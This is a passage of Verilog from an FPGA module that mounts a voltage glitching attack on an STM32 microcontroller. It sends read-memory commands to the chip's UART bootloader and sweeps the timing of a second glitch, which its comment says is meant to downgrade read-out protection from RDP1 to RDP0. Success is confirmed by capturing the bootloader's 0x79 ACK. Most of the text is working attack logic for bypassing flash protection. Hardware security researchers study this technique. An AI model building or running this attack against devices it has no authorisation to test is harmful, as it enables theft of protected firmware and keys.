                    end else if (uart_tx_bit == 11) begin // stop bit
                        uart_tx_line <= 1;
                        uart_tx_bit   <= 0;
                        uart_fsm_state <= uart_fsm_state + 1;
                    end
                end else if (uart_byte_sent == 0 && uart_fsm_state == 7) begin // wait one cycle
                    uart_ack_timeout <= 0;
                    if (uart_delay_cnt >= DELAY_TIME) begin
                        uart_tx_bit    <= 0;
                        uart_delay_cnt <= 0;
                        uart_fsm_state <= uart_fsm_state + 1;
                        uart_tx_tick   <= 0;
                    end else begin
                        uart_tx_bit    <= 0;
                        uart_delay_cnt <= uart_delay_cnt + 1;
                    end
                end else if (uart_byte_sent == 0 && uart_fsm_state == 8) begin // send address byte 1
                    if (uart_tx_bit == 1) begin // start bit
                        uart_tx_line <= 0;
                    end else if (uart_tx_bit == 2) begin
                        uart_tx_line <= address_table[mem_index][1][0];
                    end else if (uart_tx_bit == 3) begin
                        uart_tx_line <= address_table[mem_index][1][1];
                    end else if (uart_tx_bit == 4) begin
                        uart_tx_line <= address_table[mem_index][1][2];
                    end else if (uart_tx_bit == 5) begin
                        uart_tx_line <= address_table[mem_index][1][3];
                    end else if (uart_tx_bit == 6) begin
                        uart_tx_line <= address_table[mem_index][1][4];
                    end else if (uart_tx_bit == 7) begin
                        uart_tx_line <= address_table[mem_index][1][5];
                    end else if (uart_tx_bit == 8) begin
                        uart_tx_line <= address_table[mem_index][1][6];
                    end else if (uart_tx_bit == 9) begin
                        uart_tx_line <= address_table[mem_index][1][7];
                    end else if (uart_tx_bit == 10) begin // even parity
                        uart_tx_line <= address_table[mem_index][1][0] ^ address_table[mem_index][1][1] ^ address_table[mem_index][1][2] ^ address_table[mem_index][1][3] ^ address_table[mem_index][1][4] ^ address_table[mem_index][1][5] ^ address_table[mem_index][1][6] ^ address_table[mem_index][1][7];
                    end else if (uart_tx_bit == 11) begin // stop bit
                        uart_tx_line <= 1;
                        uart_tx_bit   <= 0;
                        uart_fsm_state <= uart_fsm_state + 1;
                    end
                end else if (uart_byte_sent == 0 && uart_fsm_state == 9) begin // wait one cycle
                    uart_ack_timeout <= 0;
                    if (uart_delay_cnt >= DELAY_TIME) begin
                        uart_tx_bit    <= 0;
                        uart_delay_cnt <= 0;
                        uart_tx_tick   <= 0;
                        uart_fsm_state <= uart_fsm_state + 1;
                    end else begin
                        uart_tx_bit    <= 0;
                        uart_delay_cnt <= uart_delay_cnt + 1;
                    end
                end else if (uart_byte_sent == 0 && uart_fsm_state == 10) begin // send address byte 2
                    if (uart_tx_bit == 1) begin // start bit
                        uart_tx_line <= 0;
                    end else if (uart_tx_bit == 2) begin
                        uart_tx_line <= address_table[mem_index][2][0];
                    end else if (uart_tx_bit == 3) begin
                        uart_tx_line <= address_table[mem_index][2][1];
                    end else if (uart_tx_bit == 4) begin
                        uart_tx_line <= address_table[mem_index][2][2];
                    end else if (uart_tx_bit == 5) begin
                        uart_tx_line <= address_table[mem_index][2][3];
                    end else if (uart_tx_bit == 6) begin
                        uart_tx_line <= address_table[mem_index][2][4];
                    end else if (uart_tx_bit == 7) begin
                        uart_tx_line <= address_table[mem_index][2][5];
                    end else if (uart_tx_bit == 8) begin
                        uart_tx_line <= address_table[mem_index][2][6];
                    end else if (uart_tx_bit == 9) begin
                        uart_tx_line <= address_table[mem_index][2][7];
                    end else if (uart_tx_bit == 10) begin // even parity
                        uart_tx_line <= address_table[mem_index][2][0] ^ address_table[mem_index][2][1] ^ address_table[mem_index][2][2] ^ address_table[mem_index][2][3] ^ address_table[mem_index][2][4] ^ address_table[mem_index][2][5] ^ address_table[mem_index][2][6] ^ address_table[mem_index][2][7];
                    end else if (uart_tx_bit == 11) begin // stop bit
                        uart_tx_line <= 1;
                        uart_tx_bit   <= 0;
                        uart_fsm_state <= uart_fsm_state + 1;
                    end
                end else if (uart_byte_sent == 0 && uart_fsm_state == 11) begin // wait one cycle
                    uart_ack_timeout <= 0;
                    if (uart_delay_cnt >= DELAY_TIME) begin
                        uart_tx_bit    <= 0;
                        uart_delay_cnt <= 0;
                        uart_tx_tick   <= 0;
                        uart_fsm_state <= uart_fsm_state + 1;
                    end else begin
                        uart_tx_bit    <= 0;
                        uart_delay_cnt <= uart_delay_cnt + 1;
                    end
                end else if (uart_byte_sent == 0 && uart_fsm_state == 12) begin // send address byte 3
                    if (uart_tx_bit == 1) begin // start bit
                        uart_tx_line <= 0;
                    end else if (uart_tx_bit == 2) begin
                        uart_tx_line <= address_table[mem_index][3][0];
                    end else if (uart_tx_bit == 3) begin
                        uart_tx_line <= address_table[mem_index][3][1];
                    end else if (uart_tx_bit == 4) begin
                        uart_tx_line <= address_table[mem_index][3][2];
                    end else if (uart_tx_bit == 5) begin
                        uart_tx_line <= address_table[mem_index][3][3];
                    end else if (uart_tx_bit == 6) begin
                        uart_tx_line <= address_table[mem_index][3][4];
                    end else if (uart_tx_bit == 7) begin
                        uart_tx_line <= address_table[mem_index][3][5];
                    end else if (uart_tx_bit == 8) begin
                        uart_tx_line <= address_table[mem_index][3][6];
                    end else if (uart_tx_bit == 9) begin
                        uart_tx_line <= address_table[mem_index][3][7];
                    end else if (uart_tx_bit == 10) begin // even parity
                        uart_tx_line <= address_table[mem_index][3][0] ^ address_table[mem_index][3][1] ^ address_table[mem_index][3][2] ^ address_table[mem_index][3][3] ^ address_table[mem_index][3][4] ^ address_table[mem_index][3][5] ^ address_table[mem_index][3][6] ^ address_table[mem_index][3][7];
                    end else if (uart_tx_bit == 11) begin // stop bit
                        uart_tx_line <= 1;
                        uart_tx_bit   <= 0;
                        uart_fsm_state <= uart_fsm_state + 1;
                    end
                end else if (uart_byte_sent == 0 && uart_fsm_state == 13) begin // wait one cycle
                    uart_ack_timeout <= 0;
                    if (uart_delay_cnt >= DELAY_TIME) begin
                        uart_tx_bit    <= 0;
                        uart_delay_cnt <= 0;
                        uart_tx_tick   <= 0;
                        uart_fsm_state <= uart_fsm_state + 1;
                    end else begin
                        uart_tx_bit    <= 0;
                        uart_delay_cnt <= uart_delay_cnt + 1;
                    end
                end else if (uart_byte_sent == 0 && uart_fsm_state == 14) begin // send address byte 4 (checksum)
                    uart_ack_timeout <= 0;
                    if (uart_tx_bit == 1) begin // start bit
                        uart_tx_line <= 0;
                    end else if (uart_tx_bit == 2) begin
                        uart_tx_line <= address_table[mem_index][4][0];
                    end else if (uart_tx_bit == 3) begin
                        uart_tx_line <= address_table[mem_index][4][1];
                    end else if (uart_tx_bit == 4) begin
                        uart_tx_line <= address_table[mem_index][4][2];
                    end else if (uart_tx_bit == 5) begin
                        uart_tx_line <= address_table[mem_index][4][3];
                    end else if (uart_tx_bit == 6) begin
                        uart_tx_line <= address_table[mem_index][4][4];
                    end else if (uart_tx_bit == 7) begin
                        uart_tx_line <= address_table[mem_index][4][5];
                    end else if (uart_tx_bit == 8) begin
                        uart_tx_line <= address_table[mem_index][4][6];
                    end else if (uart_tx_bit == 9) begin
                        uart_tx_line <= address_table[mem_index][4][7];
                    end else if (uart_tx_bit == 10) begin // even parity
                        uart_tx_line <= address_table[mem_index][4][0] ^ address_table[mem_index][4][1] ^ address_table[mem_index][4][2] ^ address_table[mem_index][4][3] ^ address_table[mem_index][4][4] ^ address_table[mem_index][4][5] ^ address_table[mem_index][4][6] ^ address_table[mem_index][4][7];
                    end else if (uart_tx_bit == 11) begin // stop bit
                        uart_tx_line <= 1;
                        uart_fsm_state <= uart_fsm_state + 1;
                        uart_rx_bits   <= 9'b0;
                        uart_tx_bit    <= 0;
                    end
                end else if (uart_byte_sent == 0 && uart_fsm_state == 15) begin // wait 5 cycles
                    uart_ack_timeout <= 0;
                    if (uart_delay_cnt >= 5*DELAY_TIME) begin
                        uart_tx_bit    <= 0;
                        uart_delay_cnt <= 0;
                        uart_tx_tick   <= 0;
                        uart_fsm_state <= uart_fsm_state + 1;
                    end else begin
                        uart_tx_bit    <= 0;
                        uart_delay_cnt <= uart_delay_cnt + 1;
                    end
                end else if (uart_byte_sent == 0 && uart_fsm_state == 16) begin // send byte count (max 256)
                    if (uart_tx_bit == 1) begin // start bit
                        uart_tx_line <= 0;
                    end else if (uart_tx_bit == 2) begin
                        uart_tx_line <= 1;
                    end else if (uart_tx_bit == 3) begin
                        uart_tx_line <= 1;
                    end else if (uart_tx_bit == 4) begin
                        uart_tx_line <= 1;
                    end else if (uart_tx_bit == 5) begin
                        uart_tx_line <= 1;
                    end else if (uart_tx_bit == 6) begin
                        uart_tx_line <= 1;
                    end else if (uart_tx_bit == 7) begin
                        uart_tx_line <= 1;
                    end else if (uart_tx_bit == 8) begin
                        uart_tx_line <= 1;
                    end else if (uart_tx_bit == 9) begin
                        uart_tx_line <= 1;
                    end else if (uart_tx_bit == 10) begin // even parity
                        uart_tx_line <= 1 ^ 1 ^ 1 ^ 1 ^ 1 ^ 1 ^ 1 ^ 1;
                    end else if (uart_tx_bit == 11) begin // stop bit
                        uart_tx_line <= 1;
                        uart_tx_bit   <= 0;
                        uart_fsm_state <= uart_fsm_state + 1;
                    end
                end else if (uart_byte_sent == 0 && uart_fsm_state == 17) begin // wait one cycle
                    uart_ack_timeout <= 0;
                    if (uart_delay_cnt >= DELAY_TIME) begin
                        uart_tx_bit    <= 0;
                        uart_delay_cnt <= 0;
                        uart_tx_tick   <= 0;
                        uart_fsm_state <= uart_fsm_state + 1;
                    end else begin
                        uart_tx_bit    <= 0;
                        uart_delay_cnt <= uart_delay_cnt + 1;
                    end
                end else if (uart_byte_sent == 0 && uart_fsm_state == 18) begin // send complement 0x00
                    if (uart_tx_bit == 1) begin // start bit
                        uart_tx_line <= 0;
                    end else if (uart_tx_bit == 2) begin
                        uart_tx_line <= 0;
                    end else if (uart_tx_bit == 3) begin
                        uart_tx_line <= 0;
                    end else if (uart_tx_bit == 4) begin
                        uart_tx_line <= 0;
                    end else if (uart_tx_bit == 5) begin
                        uart_tx_line <= 0;
                    end else if (uart_tx_bit == 6) begin
                        uart_tx_line <= 0;
                    end else if (uart_tx_bit == 7) begin
                        uart_tx_line <= 0;
                    end else if (uart_tx_bit == 8) begin
                        uart_tx_line <= 0;
                    end else if (uart_tx_bit == 9) begin
                        uart_tx_line <= 0;
                    end else if (uart_tx_bit == 10) begin // even parity
                        uart_tx_line <= 0 ^ 0 ^ 0 ^ 0 ^ 0 ^ 0 ^ 0 ^ 0;
                    end else if (uart_tx_bit == 11) begin // stop bit
                        uart_tx_line <= 1;
                        uart_fsm_state <= uart_fsm_state + 1;
                        uart_rx_bits   <= 9'b0;
                        uart_tx_bit    <= 0;
                        uart_tx_tick   <= 0;
                    end
                end

                // --------------------------------------------------------
                // Stage-2 glitch sweep: fires a second glitch while the
                // bootloader processes the memory command (RDP1 -> RDP0)
                // --------------------------------------------------------
                if (glitch2_fire == 1 && baud_measure_on == 1 && glitch2_success == 0) begin
                    glitch2_timer <= glitch2_timer + 1;
                    if (glitch2_timer >= (BASE_POS_BOOT + RANGE_GLITCH_2 + GLITCH_WIDTH + MAX_TIME_WAIT)) begin
                        glitch2_pulse <= 0;

                        if (glitch2_shift >= RANGE_GLITCH_2) begin
                            glitch2_shift <= 0;
                        end else begin
                            if (glitch2_shift_cnt >= REPEAT_GLITCH_2 && glitch2_found == 0) begin
                                glitch2_shift <= glitch2_shift + 1;
                                glitch2_shift_cnt <= 0;
                            end else begin
                                glitch2_shift_cnt <= glitch2_shift_cnt + 1;
                            end
                        end
                        glitch2_fire <= 0;
                        glitch2_timer <= 0;
                    end else if (glitch2_timer == BASE_POS_BOOT + glitch2_shift) begin
                        glitch2_pulse <= 1;
                    end else if (glitch2_timer == BASE_POS_BOOT + glitch2_shift + GLITCH_WIDTH_2) begin
                        glitch2_pulse <= 0;
                    end
                end else begin
                    glitch2_timer <= 0;
                end

                // --------------------------------------------------------
                // Bootloader UART receiver: captures the ACK byte 0x79
                // --------------------------------------------------------
                if (uart_byte_sent == 1) begin
                    if (command_rx == 0 && uart_rx_bit == 0 && wait_ack == 1) begin
                        // measure the first start-bit pulse to calibrate the baudrate
                        baud_measure_cnt <= baud_measure_cnt + 1;
                        suppress_glitch <= 1;
                    end else if (command_rx == 1 && uart_rx_bit == 0 && wait_ack == 1) begin
                        // end of the start bit: validate the measured width
                        if (baud_measure_cnt >= ((PULSE_SIGNAL*6)/10) && baud_measure_cnt <= ((PULSE_SIGNAL*13)/10)) begin
                            PULSE_SIGNAL_RECEIVE <= baud_measure_cnt;
                            uart_half_pulse     <= PULSE_SIGNAL_RECEIVE / 2;
                            uart_rx_bit         <= 0;
                            uart_fsm_state      <= 1;
                            suppress_glitch     <= 0;
                            uart_byte_sent      <= 0;
                            uart_synced         <= 1;
                            wait_ack            <= 0;
                            parse_ack           <= 0;
                        end
                    end else if (command_rx == 0 && uart_rx_bit == 0 && uart_synced == 1) begin // first start bit
                        suppress_glitch <= 1;
                        if (uart_fsm_state == 4) begin
                            rx_pulse_meas_cnt <= rx_pulse_meas_cnt + 1;
                        end else begin
                            rx_pulse_meas_cnt <= 0;
                        end

                        if (uart_rx_tick >= (PULSE_SIGNAL/2)) begin
                            uart_rx_tick  <= 0;
                            uart_rx_bits[0] <= command_rx;
                            uart_rx_bit   <= uart_rx_bit + 1;
                        end else begin
                            uart_rx_tick  <= uart_rx_tick + 1;
                        end
                    end else if (uart_rx_bit == 1 && uart_synced == 1) begin
                        if (uart_rx_tick >= PULSE_SIGNAL) begin
                            uart_rx_tick  <= 0;
                            uart_rx_bits[1] <= command_rx;
                            uart_rx_bit   <= uart_rx_bit + 1;
                        end else begin
                            uart_rx_tick  <= uart_rx_tick + 1;
                        end

                        if (!(uart_fsm_state == 4 && command_rx == 0)) begin
                            rx_pulse_meas_cnt <= rx_pulse_meas_cnt + 1;
                        end else if (uart_fsm_state == 4 && command_rx == 1) begin
                            PULSE_READ <= rx_pulse_meas_cnt;
                            rx_pulse_meas_cnt <= 0;
                        end
                    end else if (uart_rx_bit == 2 && uart_synced == 1) begin
                        if (uart_rx_tick >= PULSE_SIGNAL) begin
                            uart_rx_tick  <= 0;
                            uart_rx_bits[2] <= command_rx;
                            uart_rx_bit   <= uart_rx_bit + 1;
                        end else begin
                            uart_rx_tick  <= uart_rx_tick + 1;
                        end
                    end else if (uart_rx_bit == 3 && uart_synced == 1) begin
                        if (uart_rx_tick >= PULSE_SIGNAL) begin
                            uart_rx_tick  <= 0;
                            uart_rx_bits[3] <= command_rx;
                            uart_rx_bit   <= uart_rx_bit + 1;
                        end else begin
                            uart_rx_tick  <= uart_rx_tick + 1;
                        end
                    end else if (uart_rx_bit == 4 && uart_synced == 1) begin
                        if (uart_rx_tick >= PULSE_SIGNAL) begin
                            uart_rx_tick  <= 0;
                            uart_rx_bits[4] <= command_rx;
                            uart_rx_bit   <= uart_rx_bit + 1;
                        end else begin
                            uart_rx_tick  <= uart_rx_tick + 1;
                        end
                    end else if (uart_rx_bit == 5 && uart_synced == 1) begin
                        if (uart_rx_tick >= PULSE_SIGNAL) begin
                            uart_rx_tick  <= 0;
                            uart_rx_bits[5] <= command_rx;
                            uart_rx_bit   <= uart_rx_bit + 1;
                        end else begin
                            uart_rx_tick  <= uart_rx_tick + 1;
                        end
                    end else if (uart_rx_bit == 6 && uart_synced == 1) begin
                        if (uart_rx_tick >= PULSE_SIGNAL) begin
                            uart_rx_tick  <= 0;
                            uart_rx_bits[6] <= command_rx;
                            uart_rx_bit   <= uart_rx_bit + 1;
                        end else begin
                            uart_rx_tick  <= uart_rx_tick + 1;
                        end
                    end else if (uart_rx_bit == 7 && uart_synced == 1) begin
                        if (uart_rx_tick >= PULSE_SIGNAL) begin
                            uart_rx_tick  <= 0;
                            uart_rx_bits[7] <= command_rx;
                            uart_rx_bit   <= uart_rx_bit + 1;
                        end else begin
                            uart_rx_tick  <= uart_rx_tick + 1;
                        end
                    end else if (uart_rx_bit == 8 && uart_synced == 1) begin
                        if (uart_rx_tick >= PULSE_SIGNAL) begin
                            uart_rx_tick  <= 0;
                            uart_rx_bits[8] <= command_rx;
                            uart_rx_bit   <= uart_rx_bit + 1;
                            parse_ack     <= 1;
                        end else begin
                            uart_rx_tick  <= uart_rx_tick + 1;
                        end
                    end else begin
                        uart_rx_tick <= 0;
                    end

                    // Validate the captured frame (ACK 0x79, LSB first)
                    if (parse_ack == 1) begin
                        if (uart_rx_bits[0] == 0 && uart_rx_bits[1] == 1 && uart_rx_bits[2] == 0 && uart_rx_bits[3] == 0 && uart_rx_bits[4] == 1 && uart_rx_bits[5] == 1 && uart_rx_bits[6] == 1 && uart_rx_bits[7] == 1 && uart_rx_bits[8] == 0) begin
                            uart_byte_sent <= 0;
                            uart_rx_bit    <= 0;
                            if (uart_fsm_state == 4) begin
                                glitch2_success <= 1;
                                bootloader_led  <= 1;
                                glitch2_found   <= 1;
                                uart_fsm_state  <= 5;
                            end
                            parse_ack <= 0;
                        end else begin
                            uart_rx_bit <= 0;
                            uart_byte_sent <= 0;

                            if (uart_fsm_state >= 4) begin
                                uart_fsm_state <= 1; // repeat the cycle until the ACK is captured
                                if (ack_wait_cnt > ack_delay_est && baud_measure_on == 0 && baud_meas_iter <= 100) begin
                                    ack_delay_est <= (ack_wait_cnt < (2*PULSE_SIGNAL_RECEIVE)) ? ack_wait_cnt : (2*PULSE_SIGNAL_RECEIVE);
                                    baud_meas_iter <= baud_meas_iter + 1;
                                end
                            end

                            parse_ack <= 0;

                            if (uart_fsm_state == 0 && uart_synced == 1) begin
                                uart_fsm_state <= 1;
                            end
                        end
                    end
                end
            end else if (process_done == 1) begin
                // Process finished: keep the target powered and stop glitching
                target_power  <= 1;
                glitch1_pulse <= 0;
                glitch2_pulse <= 0;
                bootloader_request <= 1;
                bootloader_led <= 1;
            end
        end
    end

    //-------------------------------------------------------
    // 5) Output assignments
    //-------------------------------------------------------
    // During stage 1 the glitch output comes from glitch1_pulse; during
    // stage 2 it comes from glitch2_pulse (unless suppressed while RX is busy)
    assign glitch_signal = (glitch2_run == 0) ? glitch1_pulse : ((suppress_glitch == 1) ? 0 : glitch2_pulse);
    assign power_signal  = target_power;
    assign sclk          = swd_clk_out;
    // swdio is tri-stated (1'bz) while reading so the target can drive it
    assign swdio         = (swd_read_mode == 0) ? swd_io_drive : 1'bz;
    assign output_swd    = target_power;
    // always high: forces the STM32 to boot into the internal (system memory) bootloader
    assign go_to_bootloader = 1'b1;
    assign command_tx    = uart_tx_line; // UART TX to the bootloader
    assign status_bootloader = bootloader_led;
    assign hash_added_status = mem_sel_pressed;
    assign monitor_tx    = command_tx;
    assign monitor_rx    = command_rx;
    assign width_sig     = width_toggle;
endmodule
